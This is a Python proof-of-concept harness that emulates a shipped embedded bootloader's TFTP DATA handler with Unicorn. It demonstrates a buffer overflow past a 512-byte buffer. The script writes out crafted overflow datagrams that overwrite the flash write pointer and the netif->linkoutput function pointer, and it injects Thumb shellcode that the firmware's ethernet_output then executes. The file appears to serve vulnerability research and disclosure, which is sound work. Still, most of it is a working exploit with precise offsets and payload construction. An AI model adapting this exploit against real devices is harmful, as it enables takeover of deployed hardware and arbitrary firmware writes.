#!/usr/bin/env python3
"""Function-level rehosting of the shipped Clearpath Core MCU *bootloader* TFTP DATA
handler (sub_80016E0) to demonstrate the unbounded copy into the 512-byte BSS buffer
at 0x20000478, the resulting corruption of the flash write pointer (0x20000680) and of
`struct netif` (0x2000069C -> output 0x200006B0 / linkoutput 0x200006B4), and the
indirect call through `netif->linkoutput` performed by the firmware's own
ethernet_output (sub_8003BC4).

The harness executes *firmware code from the shipped image*; only lwIP allocation,
send and STM32 flash-MMIO primitives are stubbed (documented in STUBS).
"""
import json
import struct
import sys

from unicorn import (Uc, UC_ARCH_ARM, UC_MODE_THUMB, UC_MODE_LITTLE_ENDIAN,
                     UC_HOOK_CODE, UC_HOOK_MEM_FETCH_UNMAPPED)
from unicorn.arm_const import (UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                               UC_ARM_REG_R3, UC_ARM_REG_SP, UC_ARM_REG_LR,
                               UC_ARM_REG_PC)

# ---------------------------------------------------------------- addresses
FLASH_BASE = 0x08000000
RAM_BASE = 0x20000000
RAM_SIZE = 0x20000
STACK_TOP = 0x2001F000
SENTINEL = 0x2001FFF0          # return address used to stop a top-level call
HIJACK_TRAP = 0x2001FF00       # attacker-chosen netif->linkoutput target
SHELLCODE = 0x20000578         # offset 0x100 inside the overflow destination
SHELL_MAGIC_ADDR = 0x2000F000
SHELL_MAGIC = 0x42
STATE = 0x20001000             # TFTP connection state (552 bytes in firmware)
PBUF = 0x20001200              # forged pbuf for the DATA frame
PAYLOAD = 0x20001400           # datagram bytes
ACK_PBUF = 0x20001800          # fake pbuf handed back by stubbed pbuf_alloc
NETIF = 0x2000069C             # firmware global (struct netif)
TFTP_BUF = 0x20000478          # firmware global 512-byte DATA buffer
FLASH_PTR = 0x20000680         # firmware global flash write pointer
COUNTER = 0x20000678           # firmware global total-bytes counter

# ---------------------------------------------------------------- firmware fns
MEMSET = 0x080007AA
NTONS = 0x080040B0
PBUF_COPY_PARTIAL = 0x08004808
FLASH_WRITE = 0x08000D54
HAL_FLASH_PROGRAM = 0x08002544
FLASH_UNLOCK = 0x08002750
FLASH_LOCK = 0x08002778
PBUF_ALLOC = 0x08004338
UDP_SENDTO = 0x08004E8C
PBUF_FREE = 0x0800425C
CANCEL = 0x08003C78
UDP_REMOVE_A = 0x08004F2C
UDP_REMOVE_B = 0x08004F80
SET_FLAG = 0x08000C14
GET_TICK = 0x08002EF0
ETH_TX_RING = 0x080018B0
DATA_HANDLER = 0x080016E0
ETHERNET_OUTPUT = 0x08003BC4
PBUF_ADD_HEADER = 0x080040F8

# STUBS: stubbed firmware/runtime primitives (everything else is real firmware code)
#  memset                    - libc
#  ntohs                     - lwIP byte-order helper
#  HAL_FLASH_Program         - STM32 flash MMIO, emulated as a RAM/flash write
#  FLASH_Unlock / FLASH_Lock - register-only, no state
#  pbuf_alloc / pbuf_free    - lwIP pool allocation, replaced by one static pbuf
#  udp_sendto                - would need a live lwIP stack; recorded, returns ERR_OK
#  udp_cancel/remove, tcp timers, HAL_GetTick, eth ring kick - recorded, return 0
#  pbuf_add_header           - lwIP headroom helper, emulated (payload -= 14, len += 14)
STUB_RET0 = [FLASH_UNLOCK, FLASH_LOCK, UDP_SENDTO, PBUF_FREE, CANCEL,
             UDP_REMOVE_A, UDP_REMOVE_B, SET_FLAG, ETH_TX_RING]


class Harness:
    def __init__(self, image_path, max_datagram=1472):
        raw = open(image_path, 'rb').read()
        if len(raw) < 0x10000:
            raise SystemExit('%s is not a Core MCU image (need bootloader region)' % image_path)
        self.image = raw[:0x10000]          # bootloader occupies 0x08000000-0x0800FFFF
        self.max_datagram = max_datagram
        self.uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB | UC_MODE_LITTLE_ENDIAN)
        # whole 1 MB MCU flash: bootloader at 0x08000000, rest erased (0xFF)
        self.uc.mem_map(FLASH_BASE, 0x100000, 7)
        self.uc.mem_write(FLASH_BASE, b'\xff' * 0x100000)
        self.uc.mem_write(FLASH_BASE, self.image)
        self.uc.mem_map(RAM_BASE, RAM_SIZE, 7)
        self.flash_writes = []
        self.calls = []
        self.hijack_pc = None
        self.eth_header = None
        self.uc.hook_add(UC_HOOK_CODE, self._hook_code)
        self.uc.hook_add(UC_HOOK_MEM_FETCH_UNMAPPED, self._hook_fetch_unmapped)

    # ------------------------------------------------------------ helpers
    def rd(self, addr, n):
        return self.uc.mem_read(addr, n)

    def wr(self, addr, data):
        self.uc.mem_write(addr, bytes(data))

    def u32(self, addr):
        return struct.unpack('<I', self.rd(addr, 4))[0]

    def u16(self, addr):
        return struct.unpack('<H', self.rd(addr, 2))[0]

    def _ret(self, uc, value=0):
        lr = uc.reg_read(UC_ARM_REG_LR)
        uc.reg_write(UC_ARM_REG_R0, value)
        uc.reg_write(UC_ARM_REG_PC, lr)

    def _hook_fetch_unmapped(self, uc, access, address, size, value, user):
        self.hijack_pc = address
        uc.emu_stop()
        return True

    def _hook_code(self, uc, address, size, user):
        if address == SHELLCODE + 6:      # 'b .' of the injected Thumb stub
            self.calls.append(('SHELLCODE_LOOP', self.u32(SHELL_MAGIC_ADDR)))
            self.hijack_pc = SHELLCODE
            uc.emu_stop()
            return
        if address == HIJACK_TRAP:
            self.calls.append(('HIJACK_TRAP', uc.reg_read(UC_ARM_REG_R0),
                               uc.reg_read(UC_ARM_REG_R1)))
            self.hijack_pc = address
            uc.emu_stop()
            return
        for stub in STUB_RET0:
            if address == stub:
                self.calls.append((hex(address), uc.reg_read(UC_ARM_REG_R0),
                                   uc.reg_read(UC_ARM_REG_R1), uc.reg_read(UC_ARM_REG_R2)))
                self._ret(uc, 0)
                return
        if address == GET_TICK:
            self._ret(uc, 0x1000)
        elif address == HAL_FLASH_PROGRAM:
            typ, addr, data = (uc.reg_read(r) for r in (UC_ARM_REG_R0, UC_ARM_REG_R1,
                                                        UC_ARM_REG_R2))
            data2 = uc.reg_read(UC_ARM_REG_R3)
            self.flash_writes.append({'type': typ, 'addr': addr, 'data': data,
                                      'data2': data2, 'src': 'fw'})
            if FLASH_BASE <= addr < FLASH_BASE + 0x100000:
                if typ == 2:
                    self.wr(addr, struct.pack('<I', data))
                elif typ == 1:
                    self.wr(addr, struct.pack('<H', data & 0xFFFF))
                elif typ == 0:
                    self.wr(addr, bytes([data & 0xFF]))
            self._ret(uc, 0)
        elif address == PBUF_ALLOC:
            payload = ACK_PBUF + 0x20
            self.wr(ACK_PBUF, struct.pack('<IIHHI', 0, payload, 32, 32, 0x0101))
            self.calls.append(('pbuf_alloc', uc.reg_read(UC_ARM_REG_R0),
                               uc.reg_read(UC_ARM_REG_R1)))
            self._ret(uc, ACK_PBUF)
        elif address == PBUF_ADD_HEADER:
            p, n = uc.reg_read(UC_ARM_REG_R0), uc.reg_read(UC_ARM_REG_R1)
            payload = self.u32(p + 4)
            self.wr(p + 4, struct.pack('<I', payload - n))
            self.wr(p + 8, struct.pack('<H', (self.u16(p + 8) + n) & 0xFFFF))
            self.wr(p + 10, struct.pack('<H', (self.u16(p + 10) + n) & 0xFFFF))
            self.eth_header = payload - n
            self._ret(uc, 0)

    # ------------------------------------------------------------ setup
    def build_datagram(self, length, block=1, fill=0x00):
        dg = bytearray([0, 3, (block >> 8) & 0xFF, block & 0xFF])
        dg += bytes([fill]) * (length - 4)
        return bytes(dg)

    def setup(self, datagram, netif_linkoutput=None,
              netif_output=None, flash_ptr=0x080E0000, block=1):
        uc = self.uc
        # TFTP connection state as the WRQ handler sub_80015E8 leaves it
        self.wr(STATE, b'\x00' * 552)
        self.wr(STATE + 532, struct.pack('<I', block - 1))
        self.wr(STATE + 536, struct.pack('<I', 0))
        # firmware globals
        self.wr(COUNTER, struct.pack('<I', 0))
        self.wr(FLASH_PTR, struct.pack('<I', 0x08010000))
        # struct netif as ethernetif_init leaves it (ip 192.168.131.2, gw .1, /24)
        self.wr(NETIF, b'\x00' * 0x60)
        self.wr(NETIF + 4, struct.pack('<I', 0x0283A8C0))
        self.wr(NETIF + 8, struct.pack('<I', 0x00FFFFFF))
        self.wr(NETIF + 12, struct.pack('<I', 0x0183A8C0))
        self.wr(NETIF + 36, struct.pack('<H', 1500))
        self.wr(NETIF + 38, bytes([0x00, 0x11, 0x22, 0x33, 0x44, 0x55]))
        self.wr(NETIF + 44, bytes([6]))
        self.wr(NETIF + 46, b'st')
        self.wr(NETIF + 20, struct.pack('<I', 0x08006A75))   # etharp_output
        self.wr(NETIF + 24, struct.pack('<I', 0x080019B1))   # low_level_output
        # forged pbuf + datagram
        self.wr(PAYLOAD, datagram)
        self.wr(PBUF, struct.pack('<IIHHBBBB', 0, PAYLOAD, len(datagram),
                                  len(datagram), 0x04, 0x01, 1, 0))
        if netif_linkoutput is not None:
            self.wr(NETIF + 24, struct.pack('<I', netif_linkoutput))
        if netif_output is not None:
            self.wr(NETIF + 20, struct.pack('<I', netif_output))
        self.target_flash_ptr = flash_ptr
        # place the attacker-chosen flash destination into the overflow payload
        self.overflow_target = flash_ptr

    # ------------------------------------------------------------ run
    def call(self, fn, args, stop=SENTINEL):
        uc = self.uc
        uc.reg_write(UC_ARM_REG_SP, STACK_TOP)
        for i, a in enumerate(args):
            if i < 4:
                uc.reg_write([UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                              UC_ARM_REG_R3][i], a)
            else:
                self.wr(STACK_TOP + 4 * (i - 4), struct.pack('<I', a))
        uc.reg_write(UC_ARM_REG_LR, stop)
        try:
            uc.emu_start(fn | 1, stop, count=200000)
        except Exception as e:                                  # noqa: BLE001
            return 'exc:%s' % e
        return 'ok'

    def run_data_handler(self, datagram_len, blob=None, **kw):
        """Build a DATA frame.  `blob` maps a byte offset (relative to the copy
        destination 0x20000478) to raw attacker bytes written there."""
        dg = bytearray(self.build_datagram(datagram_len, block=kw.get('block', 1)))
        if blob:
            body = bytearray(dg[4:])
            for off, data in blob.items():
                assert off + len(data) <= len(body), 'offset %#x beyond copied bytes' % off
                body[off:off + len(data)] = data
            dg = bytes(dg[:4]) + bytes(body)
        self.setup(bytes(dg), **kw)
        return self.call(DATA_HANDLER, [STATE, ACK_PBUF, PBUF, STATE + 128, 40000])

    @staticmethod
    def netif_blob(output=0x08006A75, linkoutput=None, ip=0x0283A8C0,
                   mask=0x00FFFFFF, gw=0x0183A8C0):
        """Attacker bytes that recreate struct netif (base 0x2000069C) inside the
        overflow, with chosen function pointers."""
        lo = (HIJACK_TRAP | 1) if linkoutput is None else linkoutput
        return (struct.pack('<IIII', 0, ip, mask, gw)              # +0x00 next, ip, mask, gw
                + struct.pack('<III', 0x08003B21, output, lo)      # +0x10 input, output, linkoutput
                + struct.pack('<II', 0, 0)                         # +0x1C status/link callback
                + struct.pack('<H', 1500) + bytes([0, 0x11, 0x22, 0x33, 0x44, 0x55])
                + bytes([6, 0x0A]) + b'st')

    def overflow_payload(self, flash_ptr=0x080E0000, **netif_kw):
        """Full attacker body: flash write pointer at +0x208, struct netif at +0x224."""
        return {0x208: struct.pack('<I', flash_ptr),
                0x224: self.netif_blob(**netif_kw)}

    def snapshot(self):
        return {
            'flash_ptr': '0x%08x' % self.u32(FLASH_PTR),
            'counter': '0x%08x' % self.u32(COUNTER),
            'netif_output': '0x%08x' % self.u32(NETIF + 20),
            'netif_linkoutput': '0x%08x' % self.u32(NETIF + 24),
            'netif_ip': '0x%08x' % self.u32(NETIF + 4),
        }

    def check_eth_output(self):
        """Run firmware ethernet_output(netif, pbuf, src, dst, type): the tail call is
        `ldr r3,[netif+0x18]; bx r3` inside the shipped image."""
        self.wr(PAYLOAD, b'\x00' * 64)
        self.wr(PBUF, struct.pack('<IIHHBBBB', 0, PAYLOAD + 32, 32, 32, 0x04, 0x01, 1, 0))
        self.calls = []
        r = self.call(ETHERNET_OUTPUT, [NETIF, PBUF, 0x20001900, 0x20001910, 0x0008])
        return r, self.hijack_pc, self.calls


def main():
    img = sys.argv[1] if len(sys.argv) > 1 else 'core_firmware.bin'
    h = Harness(img)
    out = {'image': img,
           'target': 'Clearpath Core MCU bootloader (image[0:0x10000] at 0x08000000)',
           'note': 'All DATA-handler/copy/flash/ethernet_output code is the shipped image; '
                   'only lwIP allocation/send and STM32 flash MMIO are stubbed.'}

    # 1. control: normal 516-byte DATA block (512-byte payload exactly fills the buffer)
    out['control_516'] = {'ret': h.run_data_handler(516),
                          'state': h.snapshot(),
                          'flash_write_count': len(h.flash_writes),
                          'first_flash_addr': hex(h.flash_writes[0]['addr']) if h.flash_writes else None,
                          'last_flash_addr': hex(h.flash_writes[-1]['addr']) if h.flash_writes else None}
    h.flash_writes = []

    # 2. 608-byte DATA block: 604 bytes copied.  This is the smallest payload that
    #    reaches netif->linkoutput (+0x23C) while staying below the lwIP heap; the
    #    650-byte Ethernet frame fits in one 1024-byte PBUF_POOL buffer, so the DATA
    #    handler sees pbuf->tot_len == pbuf->len and takes the vulnerable path.
    ov = h.overflow_payload(flash_ptr=0x080E0000)
    out['overflow_608'] = {'ret': h.run_data_handler(608, blob=ov),
                            'state': h.snapshot(),
                            'flash_write_count': len(h.flash_writes),
                            'first_flash_addr': hex(h.flash_writes[0]['addr']) if h.flash_writes else None,
                            'last_flash_addr': hex(h.flash_writes[-1]['addr']) if h.flash_writes else None}

    # 3. largest single-pbuf datagram: 982-byte payload -> 1024-byte frame, 978 copied
    h.flash_writes = []
    out['overflow_982'] = {'ret': h.run_data_handler(982, blob=ov),
                            'state': h.snapshot(),
                            'flash_write_count': len(h.flash_writes),
                            'first_flash_addr': hex(h.flash_writes[0]['addr']) if h.flash_writes else None}

    # 4. injected Thumb shellcode in the overflow buffer, reached through linkoutput
    shell = (b'\x42\x20'            # movs r0, #0x42
             b'\x01\x49'            # ldr  r1, [pc, #4]  -> 0x20000580
             b'\x08\x60'            # str  r0, [r1]
             b'\xfe\xe7'            # b    .
             + struct.pack('<I', SHELL_MAGIC_ADDR))
    h.flash_writes = []
    h.wr(SHELL_MAGIC_ADDR, b'\x00' * 4)
    ov3 = h.overflow_payload(flash_ptr=0x080E0000, linkoutput=(SHELLCODE | 1))
    ov3[0x100] = shell
    r3 = h.run_data_handler(608, blob=ov3)
    ret3, pc3, calls3 = h.check_eth_output()
    out['shellcode_execution'] = {
        'data_handler_ret': r3,
        'ethernet_output_ret': ret3,
        'executed_at': hex(pc3) if pc3 else None,
        'shell_magic_mem': '0x%08x' % h.u32(SHELL_MAGIC_ADDR),
        'shell_magic_expected': hex(SHELL_MAGIC),
        'flash_write_count': len(h.flash_writes)}

    # 5. after the overflow, the firmware's ethernet_output does `ldr r3,[netif+0x18]; bx r3`
    h.flash_writes = []
    ov2 = h.overflow_payload(flash_ptr=0x080E0000, linkoutput=HIJACK_TRAP | 1)
    h.run_data_handler(608, blob=ov2)
    before = h.snapshot()
    ret, pc, calls = h.check_eth_output()
    out['control_flow'] = {'call_ret': ret,
                           'netif_linkoutput_after_overflow': before['netif_linkoutput'],
                           'hijacked_pc': hex(pc) if pc else None}

    print(json.dumps(out, indent=2, default=str))


if __name__ == '__main__':
    main()
